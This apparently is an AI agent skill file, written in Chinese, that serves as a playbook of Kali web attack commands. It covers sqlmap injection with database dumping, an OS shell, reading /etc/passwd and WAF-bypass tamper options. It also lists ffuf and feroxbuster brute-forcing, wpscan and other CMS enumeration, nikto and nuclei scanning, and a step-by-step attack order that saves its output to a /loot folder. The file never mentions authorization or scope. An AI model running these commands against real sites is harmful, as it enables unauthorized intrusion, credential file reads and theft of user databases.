---
disable-model-invocation: true
name: hs-kali-kali-web-tools-skill
description: "Kali Web 攻击工具集（sqlmap 深度 / burp / CMS 专项）｜# Kali Web 攻击工具集（sqlmap 深度 / burp / CMS 专项）"
metadata:
  tags: "kali,web,攻击工具集,sqlmap,深度,burp,cms,专项,kali-web-tools,skill,md"
  category: "kali"
---

# Kali Web 攻击工具集（sqlmap 深度 / burp / CMS 专项）

## sqlmap（注入自动化，参数决定成败）

```bash
# 基础探测（GET 参数）
sqlmap -u "http://target/item.php?id=1" -p id --batch --banner

# POST + 数据
sqlmap -u http://target/login -d "user=admin&pass=x" --batch

# 从 burp 请求文件（最可靠，把原始请求存成文件）
sqlmap -r /loot/req.txt --batch --level 3 --risk 2

# 脱库
sqlmap -u ... --dbs                          # 列库
sqlmap -u ... -D sitedb --tables             # 列表
sqlmap -u ... -D sitedb -T users --dump      # 导出

# 高级
--os-shell            # 数据库提权到系统 shell（条件苛刻）
--file-read /etc/passwd
--tamper=space2comment,between   # 绕 WAF（按需组合）
--threads=8 --flush-session      # 重扫不缓存
--technique=BEUST                # 指定注入类型
```
防误报：sqlmap 偶发误报 → `--parse-errors` 看真实报错；确认时手工复核 payload。

## 目录/参数爆破

```bash
ffuf -u http://target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,403 -of md -o /loot/ffuf.md
ffuf -u "http://target/api?FUZZ=test" -w params.txt -fs 0        # 参数名爆破
# 递归：
feroxbuster -u http://target --depth 2 --extensions php,asp,aspx,jsp,html -q
```

## CMS 专项

```bash
wpscan --url http://target --enumerate u,ap,at --plugins-detection aggressive --api-token <token>
# Joomla: joomscan；Drupal: droopescan scan drupal -u http://target
cmseek -u http://target                          # CMS 识别
```

## 漏洞扫描

```bash
nikto -h http://target -o /loot/nikto.txt
nuclei -u http://target -t cves/ -t exposures/ -severity medium,high,critical -o /loot/nuclei.txt
nuclei -l urls.txt -t nuclei-templates/http/cves/ -c 50
```
nuclei 误报率低但模板有时效 → 高危命中手工验证。

## Burp Suite（自动化用法）

```bash
burpsuite --project-file /loot/work.burp &        # GUI
# 无头模式用 burp 的 REST API 或改用 mitmproxy 脚本化：
mitmdump -w /loot/traffic.mitm -s /root/scripts/inject.py
```
Burp 核心价值在手工：Repeater 逐个验证；Intruder 爆破参数。
把 Burp 抓到的请求导出成文本文件给 sqlmap -r 是标准工作流。

## Web 探测组合拳（标准顺序）

1. 主机 http_request 手动看首页 → 技术栈指纹（headers/注释/报错页）
2. gobuster/ffuf 目录 + ffuf 参数
3. nikto/nuclei 扫已知漏洞
4. 命中注入点 → sqlmap -r 精确验证
5. CMS → 专项扫描器
